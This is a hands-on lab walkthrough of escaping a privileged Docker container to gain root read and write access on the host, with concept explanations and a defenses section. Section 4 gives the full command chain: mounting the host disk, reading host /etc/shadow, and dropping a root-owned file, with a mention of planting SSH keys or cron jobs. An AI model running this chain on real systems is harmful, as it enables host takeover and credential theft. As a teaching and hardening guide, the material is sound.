# Privileged Container Escape — Lab Notes

A hands-on walkthrough of escaping a deliberately misconfigured (`--privileged`)
Docker container to read and write the host filesystem. Built in an isolated lab
VM for learning and to reproduce the classic "privileged container" pattern seen
on CTF boxes.

> **Scope / ethics:** Everything below was performed on a disposable lab VM that
> the author owns and controls. Container-escape techniques should only ever be
> exercised against infrastructure you own or are explicitly authorized to test.

---

## 1. Objective

Reproduce, from scratch, the full chain:

> land as an unprivileged user in a container → discover it's privileged →
> escalate to root *inside* the container → mount the host disk → read/write the
> host as root.

The goal was understanding *why each step works*, not just running commands.

---

## 2. Key concepts (the mental model)

### Containers are processes, not VMs
A container is **not** a second operating system. It's an ordinary Linux process
on the host, wrapped in kernel features that give it a restricted *view* and
restricted *powers*. Two features do the work:

- **Namespaces** — control what a process can *see* (its own PID list, mounts,
  network, hostname). This is the "isolation."
- **Cgroups** — control what a process can *use* (CPU, memory, I/O).

Because a container is just a wrapped process, it **shares the host kernel**.
There is no hypervisor wall between the container and the host — only the kernel
deciding what the process is allowed to do.

### Userland vs. kernel
- **Userland (user space):** where all normal programs run, restricted by the CPU.
  Cannot touch hardware or mount disks directly.
- **Kernel space:** the trusted core with full hardware access. Only the kernel
  runs here. Device drivers live here too.
- The only way to cross from userland into the kernel is a **system call**
  (syscall). Privilege checks — including capability checks — happen *at this
  boundary*.

A container image ships only the **userland** (files, libraries, shell, package
manager) — **not a kernel**. That's why an "Ubuntu" container can run on a
Debian-family host and report the *host's* kernel version: userland from the
image, kernel from the host.

### Capabilities = root split into pieces
Traditional Unix was all-or-nothing: uid 0 (root) could do everything, everyone
else almost nothing. **Capabilities** break root into ~40 independent privileges
that can be granted individually (least privilege). Examples:

| Capability | Grants |
|---|---|
| `CAP_NET_BIND_SERVICE` | bind to ports < 1024 |
| `CAP_NET_RAW` | craft raw packets (e.g. `ping`) |
| `CAP_SYS_MODULE` | load kernel modules (→ direct kernel-land access) |
| `CAP_SYS_ADMIN` | mount filesystems + a large catch-all of other ops |

The kernel checks for the **specific** capability at syscall time — it no longer
just asks "are you uid 0?".

### Capability sets (per process)
Each process carries several sets; two matter most here:

- **Permitted** — the capabilities you're *allowed* to activate (the ceiling).
- **Effective** — the capabilities *currently active*; this is the set the kernel
  checks when you attempt a privileged operation.
- **Bounding** — a hard ceiling on what can ever be gained.

Analogy: *permitted* = keys on your keyring; *effective* = the key in your hand.
The lock (kernel) only checks the key in your hand.

### Where capabilities come from
A process can never grant itself a capability it doesn't have — capabilities only
flow **downward** from a privileged parent. Containers are created by the Docker
daemon (`dockerd`), which runs as **root** on the host with the full set. At
container-creation time the daemon decides which slice to pass down:

- **Default run** → daemon trims the set (drops `CAP_SYS_ADMIN` and other
  dangerous caps).
- **`--privileged`** → daemon passes the **full** set down.

So a privileged container is "born over-privileged" — the vulnerability is a
delegation decision made *before* any shell exists.

### Docker architecture
```
docker (client) → dockerd (daemon, root) → containerd → runc → kernel
```
- `docker` — thin client; just sends requests.
- `dockerd` — the root **daemon** / manager (holds the socket, makes delegation
  decisions).
- `containerd` / `runc` — the **runtime** that actually creates the container by
  making the kernel calls.

The daemon's control socket is root-owned (`root:docker`), which is why
membership in the `docker` group is effectively **root-equivalent**.

---

## 3. Lab setup

### Dockerfile
A container that is both *vulnerable* (run privileged) and *loginable* (SSH + a
sudo-enabled test user), so it mimics "landing on a remote box."

```dockerfile
FROM ubuntu:22.04

RUN apt-get update && \
    apt-get install -y openssh-server sudo libcap2-bin iproute2 && \
    mkdir /var/run/sshd

# Lab-only test user (do not do this on anything real)
RUN useradd -m -s /bin/bash testuser && \
    echo 'testuser:<lab-password>' | chpasswd && \
    usermod -aG sudo testuser && \
    echo 'testuser ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers

RUN sed -i 's/#\?PasswordAuthentication.*/PasswordAuthentication yes/' /etc/ssh/sshd_config && \
    sed -i 's/#\?PermitRootLogin.*/PermitRootLogin no/' /etc/ssh/sshd_config

EXPOSE 22
CMD ["/usr/sbin/sshd", "-D"]
```

**Note on the two deliberate weaknesses:**
1. `--privileged` at run time (below) — the *container escape* primitive.
2. The passwordless `sudo` rule — a stand-in for an in-container privesc. On a
   real box this would be its own separate vulnerability to find. The two are
   independent links in the chain.

### Build and run
```bash
# Build the image (recipe → image)
docker build -t escape-lab .

# Run a container (image → running instance) — --privileged is the misconfig
docker run -d --rm --name escape-lab --privileged -p 2222:22 escape-lab

# Confirm it's up
docker ps
```

Flags: `-d` detached, `--rm` auto-remove on stop, `--privileged` full capability
set, `-p 2222:22` host port 2222 → container SSH (22).

---

## 4. The escape, step by step

### Step 0 — Land as the unprivileged user
```bash
ssh testuser@localhost -p 2222
```

### Step 1 — Confirm you're in a container
```bash
ls -la /.dockerenv                  # exists only inside Docker
cat /etc/os-release | grep PRETTY   # => Ubuntu (differs from the host distro)
uname -r                            # => the HOST's kernel version
```

The tell: the container reports an OS from its image but a **kernel that the
image's distro never shipped** — because it's the host's kernel. Confirmed by
running `uname -r` on the host and seeing an identical value. Userland from the
image, kernel from the host.

### Step 2 — Enumerate capabilities (as the unprivileged user)
```bash
capsh --print | grep -i sys_admin
grep Cap /proc/self/status
```

Observed:
```
CapInh: 0000000000000000
CapPrm: 0000000000000000
CapEff:  0000000000000000      <- EMPTY: no active powers
CapBnd: 000001ffffffffff       <- FULL: the container's ceiling is "everything"
CapAmb: 0000000000000000
```

Interpretation: **`CapBnd` full** proves the *container* is privileged, but
**`CapEff` empty** means *this user* holds no active capabilities. The power is
"in the building, but not in your hands."

### Step 3 — Attempt the mount (expected to fail)
```bash
mkdir -p /tmp/host && mount /dev/sda1 /tmp/host
# mount: /tmp/host: must be superuser to use mount.
```

Denied — the kernel checked the **effective** set for `CAP_SYS_ADMIN`, found zero,
and refused. *Privileged container ≠ you can escape, until you're root inside.*

### Step 4 — Escalate to root inside the container
```bash
sudo -i
grep Cap /proc/self/status
```

Observed after escalation:
```
CapInh: 0000000000000000
CapPrm: 000001ffffffffff       <- now FULL
CapEff:  000001ffffffffff      <- now FULL: CAP_SYS_ADMIN is active
CapBnd: 000001ffffffffff
CapAmb: 0000000000000000
```

Becoming root raised permitted + effective **up to the bounding ceiling**. The
key (`CAP_SYS_ADMIN`) is now in hand.

### Step 5 — Identify the host disk
```bash
lsblk
```

The host's root partition (e.g. `/dev/sda1`, a full-size disk) is visible — which
*should not* happen in a hardened container, where host block devices aren't
exposed. Seeing it is the `--privileged` misconfiguration handing over the raw
disk.

### Step 6 — Mount the host filesystem (now succeeds)
```bash
mkdir -p /mnt/host
mount /dev/sda1 /mnt/host
ls /mnt/host
```

`/mnt/host` now contains the full host root filesystem (`bin`, `boot`, `etc`,
`home`, `root`, `usr`, `var`, …) — including the host's kernel image symlinks,
confirming it's the host's real disk.

### Step 7 — Prove host access (read + write as root)
```bash
# Read: host password hashes (classic "I own this box" proof)
head /mnt/host/etc/shadow

# Read: host users' home directories
ls -la /mnt/host/home/

# Write: drop a file onto the host as root
touch /mnt/host/tmp/escaped_from_container
ls -l /mnt/host/tmp/escaped_from_container   # owned by root
```

Checked from the host side, the file exists on the host, owned by `root` —
because container-root **is** host uid 0 (no user-namespace remapping by
default). Read access alone is serious; **write** access as root is full takeover
(e.g. writing an SSH key to the host's `root` authorized_keys, or a cron job).

---

## 5. A neat detail: ownership is a number, not a name

Listing a host home directory from inside the container showed it owned by
`testuser`, even though on the host it belongs to a different username.

Reason:
- The host user and the container's `testuser` are **both uid 1000**.
- The kernel stores ownership as a **number** (uid 1000), never a name.
- Each userland resolves that number via its own `/etc/passwd`, so the *same*
  uid 1000 displays as different names in different contexts.

This is the same mechanism that makes container-root dangerous: container-root and
host-root collide at **uid 0**, and the kernel cannot tell them apart.

---

## 6. Why the chain works (summary)

```
unprivileged user          -> no effective caps, mount denied
  |  (in-container privesc: separate vuln; here, planted sudo)
  v
root in container          -> effective caps raised to full (incl. CAP_SYS_ADMIN)
  |  (--privileged exposed host block devices in /dev)
  v
mount host disk            -> CAP_SYS_ADMIN permits the mount() syscall
  |
  v
read/write host as root    -> container uid 0 == host uid 0 (no userns remap)
```

Every link is a weakened default:
- capability left in the set (`--privileged`)
- host device nodes exposed (`--privileged`)
- no user-namespace remapping (Docker default)
- an in-container privesc path (environment-specific)

Break any single link and the chain fails.

---

## 7. Defenses

Run-time hardening (the fix lives on the side of whoever runs the container):

```bash
docker run -d --rm \
  --cap-drop=ALL \
  --security-opt=no-new-privileges \
  -p 2222:22 \
  escape-lab
# (and NOT --privileged)
```

- **Don't use `--privileged`.** It grants the entire capability set and exposes
  host devices.
- **Drop capabilities** (`--cap-drop=ALL`, add back only what's needed). Without
  `CAP_SYS_ADMIN`, the `mount` syscall is refused even for container-root.
- **`no-new-privileges`** blocks privilege escalation via setuid/sudo inside the
  container.
- **User-namespace remapping** (`--userns-remap`) so container-root maps to an
  unprivileged host uid — breaks the uid-0 equivalence.
- **Don't expose the Docker socket** into containers; treat `docker` group
  membership as root.
- **Avoid running app processes as root inside containers** (`USER` in the
  Dockerfile) — a compromised app then lands as an unprivileged user with an
  empty effective set.
- **Stronger isolation for untrusted workloads:** swap the low-level runtime
  (gVisor, Kata Containers) or run containers inside a VM boundary.

With these in place, re-running the walkthrough fails at Step 2/3: `CapBnd` is no
longer full, host devices don't appear in `lsblk`, and `mount` is refused.

---

## 8. Cleanup

```bash
# Inside the container
umount /mnt/host 2>/dev/null
exit            # leave the root shell, then exit SSH

# On the host
docker stop escape-lab          # --rm auto-removes it
rm -f /tmp/escaped_from_container
```

---

## 9. Enumeration quick-reference

When landing in any container, check which isolation defaults were weakened:

```bash
# Am I in a container?
ls -la /.dockerenv ; cat /proc/1/cgroup

# Capabilities
capsh --print ; grep Cap /proc/self/status

# Privileged / host devices
lsblk ; ls -l /dev | grep -E 'sd|vd|nvme'

# Exposed Docker socket
ls -la /var/run/docker.sock

# Dangerous host mounts
mount | grep -vE 'proc|sys|cgroup|tmpfs|overlay'

# Shared namespaces
ls -la /proc/1/ns/ ; ps aux

# Dangerous file capabilities
getcap -r / 2>/dev/null

# Writable kernel surface
cat /proc/sys/kernel/core_pattern
```

Automated tooling covers the same ground: `deepce`, `amicontained`, LinPEAS.
